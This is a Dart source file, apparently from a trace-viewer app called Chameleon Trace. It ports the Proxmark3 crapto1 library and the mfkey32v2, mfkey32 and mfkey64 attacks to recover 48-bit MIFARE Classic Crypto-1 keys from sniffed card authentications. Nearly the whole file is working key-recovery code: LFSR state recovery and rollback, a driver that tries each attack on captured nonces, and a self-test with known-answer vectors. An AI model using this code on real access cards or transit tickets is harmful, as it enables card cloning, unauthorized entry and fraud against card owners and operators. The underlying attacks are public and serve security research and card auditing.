// Chameleon Trace — MIFARE Classic (Crypto-1) key recovery.
//
// Port of the reference implementation used by the Proxmark3 project
// (common/crapto1/crapto1.c, common/crapto1/crypto1.c, GPL-3.0,
// Copyright (C) 2008-2014 bla <blapost@gmail.com>,
// Copyright (C) Proxmark3 contributors), and of the "mfkey32v2" attack in
// tools/mfkey/mfkey32v2.c.
//
// mfkey32v2 needs two authentication exchanges that reuse the same card key
// but saw different tag nonces, which is exactly what an HF 14A sniff capture
// gives us:
//
//   uid, nt0, {nr0}, {ar0}, nt1, {nr1}, {ar1}  ->  48 bit key
//
//   1. ar_n  = prng_successor(nt_n, 64)       (plaintext tag response)
//   2. ks2_n = {ar_n} ^ ar_n                  (32 bits of keystream)
//   3. lfsr_recovery32(ks2_0, 0)              (states matching auth #0)
//      for each state: roll back {nr0} and uid^nt0 -> candidate key,
//      then verify it by re-running auth #1 and comparing its keystream.
//
// The same file is mirrored in JavaScript at viewer-web/src/mfkey.js; both use
// the same test vectors (see test/mfkey_test.dart).

import 'dart:typed_data';

const int _lfPolyOdd = 0x29CE5C;
const int _lfPolyEven = 0x870804;

/// The reference implementation allocates 2^21 slots per table; inserts can
/// write a little past the last live slot, so keep the same capacity.
const int _tableSize = (1 << 21) + 1024;

const int _mask32 = 0xFFFFFFFF;

int _bit(int x, int n) => (x >>> n) & 1;

/// crapto1's BEBIT: selects bit `n` with the two middle bits of the index
/// flipped.
int _bebit(int x, int n) => (x >>> (n ^ 24)) & 1;

/// 1 when the population count is odd (crapto1 names it `evenparity32`).
int _parity32(int x) {
  x &= _mask32;
  x ^= x >>> 16;
  x ^= x >>> 8;
  x ^= x >>> 4;
  x &= 0xF;
  return (0x6996 >>> x) & 1;
}

/// Crypto-1 filter: 20 LFSR bits in, one keystream bit out.
int _filter(int x) {
  var f = (0xF22C0 >>> (x & 0xF)) & 16;
  f |= (0x6C9C0 >>> ((x >>> 4) & 0xF)) & 8;
  f |= (0x3C8B0 >>> ((x >>> 8) & 0xF)) & 4;
  f |= (0x1E458 >>> ((x >>> 12) & 0xF)) & 2;
  f |= (0x0D938 >>> ((x >>> 16) & 0xF)) & 1;
  return (0xEC57E80A >>> f) & 1;
}

int _swapEndian(int x) {
  x &= _mask32;
  x = ((x >>> 8) & 0x00FF00FF) | ((x & 0x00FF00FF) << 8);
  x = (x >>> 16) | (x << 16);
  return x & _mask32;
}

/// Tag nonce generator: advance the 32 bit PRNG [steps] times.
int prngSuccessor(int x, int steps) {
  x = _swapEndian(x);
  while (steps-- > 0) {
    x = ((x >>> 1) |
            (((x >>> 16) ^ (x >>> 18) ^ (x >>> 19) ^ (x >>> 21)) << 31)) &
        _mask32;
  }
  return _swapEndian(x);
}

class Crypto1State {
  Crypto1State(this.odd, this.even);

  int odd;
  int even;
}

/// Loads a 48 bit key into the LFSR.
Crypto1State crypto1Init(int key) {
  var odd = 0;
  var even = 0;
  for (var i = 47; i > 0; i -= 2) {
    odd = (odd << 1) | _bit(key, (i - 1) ^ 7);
    even = (even << 1) | _bit(key, i ^ 7);
  }
  return Crypto1State(odd & 0xFFFFFF, even & 0xFFFFFF);
}

/// Reads the 48 bit key back out of a state.
int crypto1GetLfsr(Crypto1State s) {
  var lfsr = 0;
  for (var i = 23; i >= 0; --i) {
    lfsr = (lfsr << 1) | _bit(s.odd, i ^ 3);
    lfsr = (lfsr << 1) | _bit(s.even, i ^ 3);
  }
  return lfsr;
}

int crypto1Bit(Crypto1State s, int inBit, bool isEncrypted) {
  final ret = _filter(s.odd);

  var feedin = ret & (isEncrypted ? 1 : 0);
  feedin ^= inBit & 1;
  feedin ^= _lfPolyOdd & s.odd;
  feedin ^= _lfPolyEven & s.even;

  s.even = ((s.even << 1) | _parity32(feedin)) & _mask32;
  final t = s.odd;
  s.odd = s.even;
  s.even = t;
  return ret;
}

/// Runs one 32 bit word through the cipher, returning the keystream word.
int crypto1Word(Crypto1State s, int input, bool isEncrypted) {
  var ret = 0;
  input &= _mask32;
  for (var i = 0; i < 32; i++) {
    ret |= crypto1Bit(s, _bebit(input, i), isEncrypted) << (24 ^ i);
  }
  return ret & _mask32;
}

int _lfsrRollbackBit(Crypto1State s, int inBit, bool fb) {
  s.odd &= 0xFFFFFF;

  final t = s.odd;
  s.odd = s.even;
  s.even = t;

  var out = s.even & 1;
  s.even >>>= 1;
  out ^= _lfPolyEven & s.even;
  out ^= _lfPolyOdd & s.odd;
  out ^= inBit & 1;
  final ret = _filter(s.odd);
  out ^= ret & (fb ? 1 : 0);

  s.even = (s.even | (_parity32(out) << 23)) & _mask32;
  return ret;
}

int lfsrRollbackWord(Crypto1State s, int input, bool fb) {
  var ret = 0;
  input &= _mask32;
  for (var i = 31; i >= 0; i--) {
    ret |= _lfsrRollbackBit(s, _bebit(input, i), fb) << (24 ^ i);
  }
  return ret & _mask32;
}

// --------------------------------------------------------------- recovery --

void _updateContribution(Uint32List t, int index, int m1, int m2) {
  final v = t[index];
  var p = v >>> 25;
  p = ((p << 1) | _parity32(v & m1)) & _mask32;
  p = ((p << 1) | _parity32(v & m2)) & _mask32;
  t[index] = ((p << 24) | (v & 0xFFFFFF)) & _mask32;
}

/// Extends the candidate table `t[head..tail]` by one keystream bit.
///
/// Faithful port of crapto1's pointer based `extend_table`: entries can be
/// replaced, duplicated (insert) or dropped, and inserts write past `tail`.
/// Callers must therefore process buckets from the highest index down.
int _extendTable(
  Uint32List t,
  int head,
  int tail,
  int keystreamBit,
  int m1,
  int m2,
  int inWord,
  bool contribution,
) {
  final inShifted = contribution ? ((inWord << 24) & _mask32) : 0;
  var e = tail;
  var i = head;

  t[head] = (t[head] << 1) & _mask32;

  while (i <= e) {
    final cur = t[i];
    final f0 = _filter(cur);
    final f1 = _filter(cur | 1);

    if ((f0 ^ f1) != 0) {
      t[i] = (cur | (f0 ^ keystreamBit)) & _mask32;
      if (contribution) {
        _updateContribution(t, i, m1, m2);
        t[i] = (t[i] ^ inShifted) & _mask32;
      }
      i += 1;
    } else if (f0 == keystreamBit) {
      e += 1;
      t[e] = t[i + 1];
      t[i + 1] = (cur | 1) & _mask32;
      if (contribution) {
        _updateContribution(t, i, m1, m2);
        t[i] = (t[i] ^ inShifted) & _mask32;
      }
      i += 1;
      if (contribution) {
        _updateContribution(t, i, m1, m2);
        t[i] = (t[i] ^ inShifted) & _mask32;
      }
      i += 1;
    } else {
      if (e >= head) {
        t[i] = t[e];
      }
      e -= 1;
    }

    if (i <= e) {
      t[i] = (t[i] << 1) & _mask32;
    }
  }

  return e;
}

/// Stable counting sort of `arr[head..tail]` by the top byte of each entry.
void _sortByTopByte(Uint32List arr, int head, int tail, Uint32List scratch) {
  final counts = Uint32List(256);
  final offsets = Uint32List(256);
  final n = tail - head + 1;

  for (var i = head; i <= tail; i++) {
    counts[arr[i] >>> 24]++;
  }
  var acc = 0;
  for (var i = 0; i < 256; i++) {
    offsets[i] = acc;
    acc += counts[i];
  }
  for (var i = head; i <= tail; i++) {
    scratch[offsets[arr[i] >>> 24]++] = arr[i];
  }
  arr.setRange(head, head + n, scratch);
}

/// Pairs even/odd candidate ranges that share a contribution byte, which is
/// what crapto1's `bucket_sort_intersect` does.
List<int> _pairByTopByte(
  Uint32List even,
  int eHead,
  int eTail,
  Uint32List odd,
  int oHead,
  int oTail,
  Uint32List scratch,
) {
  _sortByTopByte(even, eHead, eTail, scratch);
  _sortByTopByte(odd, oHead, oTail, scratch);

  final pairs = <int>[];
  var i = eHead;
  var j = oHead;

  while (i <= eTail && j <= oTail) {
    final be = even[i] >>> 24;
    final bo = odd[j] >>> 24;
    if (be < bo) {
      while (i <= eTail && (even[i] >>> 24) == be) {
        i++;
      }
      continue;
    }
    if (bo < be) {
      while (j <= oTail && (odd[j] >>> 24) == bo) {
        j++;
      }
      continue;
    }
    final i0 = i;
    final j0 = j;
    while (i <= eTail && (even[i] >>> 24) == be) {
      i++;
    }
    while (j <= oTail && (odd[j] >>> 24) == bo) {
      j++;
    }
    pairs.add(i0);
    pairs.add(i - 1);
    pairs.add(j0);
    pairs.add(j - 1);
  }

  return pairs;
}

void _recover(
  Uint32List odd,
  int oHead,
  int oTail,
  int oks,
  Uint32List even,
  int eHead,
  int eTail,
  int eks,
  int rem,
  int inWord,
  Uint32List scratch,
  List<int> out,
) {
  if (rem == -1) {
    for (var e = eHead; e <= eTail; e++) {
      final ev = (((even[e] << 1) ^
              _parity32(even[e] & _lfPolyEven) ^
              ((inWord & 4) != 0 ? 1 : 0)) &
          _mask32);
      for (var o = oHead; o <= oTail; o++) {
        final ov = odd[o];
        out.add((ev ^ _parity32(ov & _lfPolyOdd)) & _mask32);
        out.add(ov & _mask32);
      }
    }
    return;
  }

  var r = rem;
  for (var i = 0; i < 4; i++) {
    final before = r;
    r -= 1;
    if (before == 0) {
      break;
    }

    oks >>>= 1;
    eks >>>= 1;
    inWord >>>= 2;

    oTail = _extendTable(
      odd,
      oHead,
      oTail,
      oks & 1,
      ((_lfPolyEven << 1) | 1) & _mask32,
      (_lfPolyOdd << 1) & _mask32,
      0,
      true,
    );
    if (oTail < oHead) {
      return;
    }

    eTail = _extendTable(
      even,
      eHead,
      eTail,
      eks & 1,
      _lfPolyOdd,
      ((_lfPolyEven << 1) | 1) & _mask32,
      inWord & 3,
      true,
    );
    if (eTail < eHead) {
      return;
    }
  }

  final pairs = _pairByTopByte(even, eHead, eTail, odd, oHead, oTail, scratch);
  // Backwards like the reference: extending a bucket writes past its tail, so
  // higher buckets must already be finished.
  for (var p = pairs.length - 4; p >= 0; p -= 4) {
    _recover(
      odd,
      pairs[p + 2],
      pairs[p + 3],
      oks,
      even,
      pairs[p],
      pairs[p + 1],
      eks,
      r,
      inWord,
      scratch,
      out,
    );
  }
}

/// All LFSR states that produce the given 32 bit keystream after feeding
/// [inWord]. Returned as a flat list of `[odd, even, odd, even, ...]` pairs.
List<int> lfsrRecovery32(int ks2, int inWord) {
  ks2 &= _mask32;
  inWord &= _mask32;

  final odd = Uint32List(_tableSize);
  final even = Uint32List(_tableSize);

  var oks = 0;
  var eks = 0;
  var i = 0;

  for (i = 31; i >= 0; i -= 2) {
    oks = ((oks << 1) | _bebit(ks2, i)) & _mask32;
  }
  for (i = 30; i >= 0; i -= 2) {
    eks = ((eks << 1) | _bebit(ks2, i)) & _mask32;
  }

  // Every 21 bit value whose filter output matches the two rightmost
  // keystream bits. The reference walks 2^20 down to 0 inclusive.
  var oTail = -1;
  var eTail = -1;
  final rightOdd = oks & 1;
  final rightEven = eks & 1;
  for (i = 1 << 20; i >= 0; --i) {
    final f = _filter(i);
    if (f == rightOdd) {
      odd[++oTail] = i;
    }
    if (f == rightEven) {
      even[++eTail] = i;
    }
  }

  // Eight more keystream bits, without feedback contribution yet.
  for (i = 0; i < 4; i++) {
    oks >>>= 1;
    eks >>>= 1;
    oTail = _extendTable(odd, 0, oTail, oks & 1, 0, 0, 0, false);
    eTail = _extendTable(even, 0, eTail, eks & 1, 0, 0, 0, false);
    if (oTail < 0 || eTail < 0) {
      return <int>[];
    }
  }

  final swapped = (((inWord >>> 16) & 0xFF) |
          ((inWord << 16) & _mask32) |
          (inWord & 0xFF00)) &
      _mask32;

  final out = <int>[];
  final scratch = Uint32List(_tableSize);
  _recover(odd, 0, oTail, oks, even, 0, eTail, eks, 11, (swapped << 1) & _mask32,
      scratch, out);
  return out;
}

// ----------------------------------------------------------------- attack --

/// Recovers the 48 bit key from two authentications (mfkey32v2).
///
/// Returns `null` when the two exchanges do not share a key, reuse the same
/// tag nonce, or the capture is incomplete.
int? recoverKey({
  required int uid,
  required int nt0,
  required int nr0Enc,
  required int ar0Enc,
  required int nt1,
  required int nr1Enc,
  required int ar1Enc,
}) {
  uid &= _mask32;
  nt0 &= _mask32;
  nr0Enc &= _mask32;
  ar0Enc &= _mask32;
  nt1 &= _mask32;
  nr1Enc &= _mask32;
  ar1Enc &= _mask32;

  if (nt0 == nt1) {
    // mfkey32v2 needs two different tag challenges.
    return null;
  }

  final ar0 = prngSuccessor(nt0, 64);
  final ar1 = prngSuccessor(nt1, 64);
  final ks20 = (ar0Enc ^ ar0) & _mask32;
  final ks21 = (ar1Enc ^ ar1) & _mask32;

  final states = lfsrRecovery32(ks20, 0);

  for (var i = 0; i < states.length; i += 2) {
    final s = Crypto1State(states[i], states[i + 1]);

    lfsrRollbackWord(s, 0, false);
    lfsrRollbackWord(s, nr0Enc, true);
    lfsrRollbackWord(s, (uid ^ nt0) & _mask32, false);

    final key = crypto1GetLfsr(s);

    crypto1Word(s, (uid ^ nt1) & _mask32, false);
    crypto1Word(s, nr1Enc, true);
    if (ks21 == crypto1Word(s, 0, false)) {
      return key;
    }
  }

  return null;
}

/// Re-runs one authentication forward, returning the keystream that encrypts
/// the tag response. Used to double check a recovered key.
int keystreamFor(int key, int uid, int nt, int nrEnc) {  final s = crypto1Init(key);
  crypto1Word(s, ((uid & _mask32) ^ (nt & _mask32)) & _mask32, false);
  crypto1Word(s, nrEnc & _mask32, true);
  return crypto1Word(s, 0, false);
}

/// `091E639CB715` style formatting.
String formatKey(int key) =>
    key.toRadixString(16).padLeft(12, '0').toUpperCase();

/// A recovered key plus the attack that produced it.
class MfkeyResult {
  const MfkeyResult(this.key, this.algorithm);

  final int key;

  /// `mfkey32v2`, `mfkey32` or `mfkey64`.
  final String algorithm;
}

// Tables of crapto1's lfsr_recovery64.
const List<int> _s1 = <int>[
  0x62141, 0x310A0, 0x18850, 0x0C428, 0x06214, 0x0310A, 0x85E30, 0xC69AD,
  0x634D6, 0xB5CDE, 0xDE8DA, 0x6F46D, 0xB3C83, 0x59E41, 0xA8995, 0xD027F,
  0x6813F, 0x3409F, 0x9E6FA,
];
const List<int> _s2 = <int>[
  0x3A557B00, 0x5D2ABD80, 0x2E955EC0, 0x174AAF60, 0x0BA557B0, 0x05D2ABD8,
  0x0449DE68, 0x048464B0, 0x42423258, 0x278192A8, 0x156042D0, 0x0AB02168,
  0x43F89B30, 0x61FC4D98, 0x765EAD48, 0x7D8FDD20, 0x7EC7EE90, 0x7F63F748,
  0x79117020,
];
const List<int> _t1 = <int>[
  0x4F37D, 0x279BE, 0x97A6A, 0x4BD35, 0x25E9A, 0x12F4D, 0x097A6, 0x80D66,
  0xC4006, 0x62003, 0xB56B4, 0x5AB5A, 0xA9318, 0xD0F39, 0x6879C, 0xB057B,
  0x582BD, 0x2C15E, 0x160AF, 0x8F6E2, 0xC3DC4, 0xE5857, 0x72C2B, 0x39615,
  0x98DBF, 0xC806A, 0xE0680, 0x70340, 0x381A0, 0x98665, 0x4C332, 0xA272C,
];
const List<int> _t2 = <int>[
  0x3C88B810, 0x5E445C08, 0x2982A580, 0x14C152C0, 0x4A60A960, 0x253054B0,
  0x52982A58, 0x2FEC9EA8, 0x1156C4D0, 0x08AB6268, 0x42F53AB0, 0x217A9D58,
  0x161DC528, 0x0DAE6910, 0x46D73488, 0x25CB11C0, 0x52E588E0, 0x6972C470,
  0x34B96238, 0x5CFC3A98, 0x28DE96C8, 0x12CFC0E0, 0x4967E070, 0x64B3F038,
  0x74F97398, 0x7CDC3248, 0x38CE92A0, 0x1C674950, 0x0E33A4A8, 0x01B959D0,
  0x40DCACE8, 0x26CEDDF0,
];
const List<int> _c1 = <int>[0x846B5, 0x4235A, 0x211AD];
const List<int> _c2 = <int>[0x1A822E0, 0x21A822E0, 0x21A822E0];

/// Reverse 64 bits of keystream into candidate LFSR states.
/// Direct port of crapto1's `lfsr_recovery64`; returns `[odd, even, ...]`.
List<int> lfsrRecovery64(int ks2, int ks3) {
  ks2 &= _mask32;
  ks3 &= _mask32;

  final oks = Uint8List(32);
  final eks = Uint8List(32);
  final hi = Uint8List(32);
  final table = Uint32List(1 << 16);
  final states = <int>[];
  var low = 0;
  var win = 0;
  int i;
  int j;

  for (i = 30; i >= 0; i -= 2) {
    oks[i >> 1] = _bebit(ks2, i);
    oks[16 + (i >> 1)] = _bebit(ks3, i);
  }
  for (i = 31; i >= 0; i -= 2) {
    eks[i >> 1] = _bebit(ks2, i);
    eks[16 + (i >> 1)] = _bebit(ks3, i);
  }

  for (i = 0xFFFFF; i >= 0; --i) {
    if (_filter(i) != oks[0]) {
      continue;
    }

    var tail = 0;
    table[0] = i;
    for (j = 1; tail >= 0 && j < 29; ++j) {
      tail = _extendTable(table, 0, tail, oks[j], 0, 0, 0, false);
    }
    if (tail < 0) {
      continue;
    }

    for (j = 0; j < 19; ++j) {
      low = ((low << 1) | _parity32(i & _s1[j])) & _mask32;
    }
    for (j = 0; j < 32; ++j) {
      hi[j] = _parity32(i & _t1[j]);
    }

    for (; tail >= 0; --tail) {
      var v = table[tail];
      var ok = true;

      for (j = 0; j < 3; ++j) {
        v = (v << 1) & _mask32;
        v = (v | _parity32((i & _c1[j]) ^ (v & _c2[j]))) & _mask32;
        if (_filter(v) != oks[29 + j]) {
          ok = false;
          break;
        }
      }
      if (!ok) {
        continue;
      }

      for (j = 0; j < 19; ++j) {
        win = ((win << 1) | _parity32(v & _s2[j])) & _mask32;
      }
      win = (win ^ low) & _mask32;

      for (j = 0; j < 32; ++j) {
        win = ((win << 1) ^ hi[j] ^ _parity32(v & _t2[j])) & _mask32;
        if (_filter(win) != eks[j]) {
          ok = false;
          break;
        }
      }
      if (!ok) {
        continue;
      }

      v = ((v << 1) | _parity32(_lfPolyEven & v)) & _mask32;
      states.add((v ^ _parity32(_lfPolyOdd & win)) & _mask32);
      states.add(win);
    }
  }

  return states;
}

/// mfkey32: one tag nonce, two different reader challenges/answers.
int? recoverKey32({
  required int uid,
  required int nt,
  required int nr0Enc,
  required int ar0Enc,
  required int nr1Enc,
  required int ar1Enc,
}) {
  uid &= _mask32;
  nt &= _mask32;
  nr0Enc &= _mask32;
  ar0Enc &= _mask32;
  nr1Enc &= _mask32;
  ar1Enc &= _mask32;

  final p64 = prngSuccessor(nt, 64);
  final ks2 = (ar0Enc ^ p64) & _mask32;
  final states = lfsrRecovery32(ks2, 0);

  for (var i = 0; i < states.length; i += 2) {
    final s = Crypto1State(states[i], states[i + 1]);

    lfsrRollbackWord(s, 0, false);
    lfsrRollbackWord(s, nr0Enc, true);
    lfsrRollbackWord(s, (uid ^ nt) & _mask32, false);

    final key = crypto1GetLfsr(s);

    crypto1Word(s, (uid ^ nt) & _mask32, false);
    crypto1Word(s, nr1Enc, true);
    if (((crypto1Word(s, 0, false) ^ p64) & _mask32) == ar1Enc) {
      return key;
    }
  }

  return null;
}

/// mfkey64: one complete authentication including the encrypted tag response.
int? recoverKey64({
  required int uid,
  required int nt,
  required int nrEnc,
  required int arEnc,
  required int atEnc,
}) {
  uid &= _mask32;
  nt &= _mask32;
  nrEnc &= _mask32;
  arEnc &= _mask32;
  atEnc &= _mask32;

  final p64 = prngSuccessor(nt, 64);
  final ks2 = (arEnc ^ p64) & _mask32;
  final ks3 = (atEnc ^ prngSuccessor(p64, 32)) & _mask32;

  final states = lfsrRecovery64(ks2, ks3);

  for (var i = 0; i < states.length; i += 2) {
    final s = Crypto1State(states[i], states[i + 1]);

    lfsrRollbackWord(s, 0, false);
    lfsrRollbackWord(s, 0, false);
    lfsrRollbackWord(s, nrEnc, true);
    lfsrRollbackWord(s, (uid ^ nt) & _mask32, false);

    final key = crypto1GetLfsr(s);

    // Verify the candidate instead of trusting the first one blindly.
    final check = crypto1Init(key);
    crypto1Word(check, (uid ^ nt) & _mask32, false);
    crypto1Word(check, nrEnc, true);
    if (crypto1Word(check, 0, false) != ks2) {
      continue;
    }
    if (crypto1Word(check, 0, false) != ks3) {
      continue;
    }
    return key;
  }

  return null;
}

/// Tries the three attacks in order of cost.
///
/// [flat] holds four ints per authentication: `nt, nr, ar, at`, where `at` is
/// `-1` when the trace did not capture the tag response. Kept primitive so the
/// whole thing can run inside `Isolate.run`.
MfkeyResult? recoverFromFlat(int uid, List<int> flat) {
  final count = flat.length ~/ 4;

  for (var i = 0; i < count; i++) {
    for (var j = i + 1; j < count; j++) {
      if (flat[i * 4] == flat[j * 4]) {
        continue;
      }
      final key = recoverKey(
        uid: uid,
        nt0: flat[i * 4],
        nr0Enc: flat[i * 4 + 1],
        ar0Enc: flat[i * 4 + 2],
        nt1: flat[j * 4],
        nr1Enc: flat[j * 4 + 1],
        ar1Enc: flat[j * 4 + 2],
      );
      if (key != null) {
        return MfkeyResult(key, 'mfkey32v2');
      }
    }
  }

  for (var i = 0; i < count; i++) {
    for (var j = i + 1; j < count; j++) {
      if (flat[i * 4] != flat[j * 4]) {
        continue;
      }
      final key = recoverKey32(
        uid: uid,
        nt: flat[i * 4],
        nr0Enc: flat[i * 4 + 1],
        ar0Enc: flat[i * 4 + 2],
        nr1Enc: flat[j * 4 + 1],
        ar1Enc: flat[j * 4 + 2],
      );
      if (key != null) {
        return MfkeyResult(key, 'mfkey32');
      }
    }
  }

  for (var i = 0; i < count; i++) {
    final at = flat[i * 4 + 3];
    if (at < 0) {
      continue;
    }
    final key = recoverKey64(
      uid: uid,
      nt: flat[i * 4],
      nrEnc: flat[i * 4 + 1],
      arEnc: flat[i * 4 + 2],
      atEnc: at,
    );
    if (key != null) {
      return MfkeyResult(key, 'mfkey64');
    }
  }

  return null;
}

// ------------------------------------------------------------- self test --

/// Runs known-answer tests through the *same* code paths the UI uses.
///
/// Returns one line per check, each prefixed with `PASS` or `FAIL`, so the app
/// can show it in a dialog. `tests/mfkey_test.dart` asserts the same vectors;
/// this exists because a release build can still ship a broken port if the
/// test job was skipped.
List<String> runSelfTest() {
  final lines = <String>[];

  void check(String name, bool ok, String detail) {
    lines.add('${ok ? 'PASS' : 'FAIL'}  $name'
        '${detail.isEmpty ? '' : '   实际=$detail'}');
  }

  try {
    final key = recoverKey(
      uid: 0x12345678,
      nt0: 0x1AD8DF2B,
      nr0Enc: 0x1D316024,
      ar0Enc: 0x620EF048,
      nt1: 0x30D6CB07,
      nr1Enc: 0xC52077E2,
      ar1Enc: 0x837AC61A,
    );
    final got = key == null ? 'null' : formatKey(key);
    check('mfkey32v2 已知向量', got == 'A0A1A2A3A4A5', got);
  } catch (error) {
    check('mfkey32v2 已知向量', false, '异常 $error');
  }

  try {
    final key = recoverKey32(
      uid: 0x57DA41DA,
      nt: 0x01200145,
      nr0Enc: 0x7B70C62C,
      ar0Enc: 0x909121F2,
      nr1Enc: 0xF9206A8B,
      ar1Enc: 0x908B8981,
    );
    final got = key == null ? 'null' : formatKey(key);
    check('mfkey32 已知向量', got == 'FFFFFFFFFFFF', got);
  } catch (error) {
    check('mfkey32 已知向量', false, '异常 $error');
  }

  try {
    final key = recoverKey64(
      uid: 0x14579F69,
      nt: 0xCE844261,
      nrEnc: 0xF8049CCB,
      arEnc: 0x0525C84F,
      atEnc: 0x9431CC40,
    );
    final got = key == null ? 'null' : formatKey(key);
    check('mfkey64 已知向量', got == '091E639CB715', got);
  } catch (error) {
    check('mfkey64 已知向量', false, '异常 $error');
  }

  // End to end, exactly like pressing 解出密钥 on a single-authentication group.
  try {
    final result = recoverFromFlat(0x14579F69, <int>[
      0xCE844261, 0xF8049CCB, 0x0525C84F, 0x9431CC40,
    ]);
    final got = result == null
        ? 'null'
        : '${formatKey(result.key)}/${result.algorithm}';
    check('recoverFromFlat 端到端', got == '091E639CB715/mfkey64', got);
  } catch (error) {
    check('recoverFromFlat 端到端', false, '异常 $error');
  }

  return lines;
}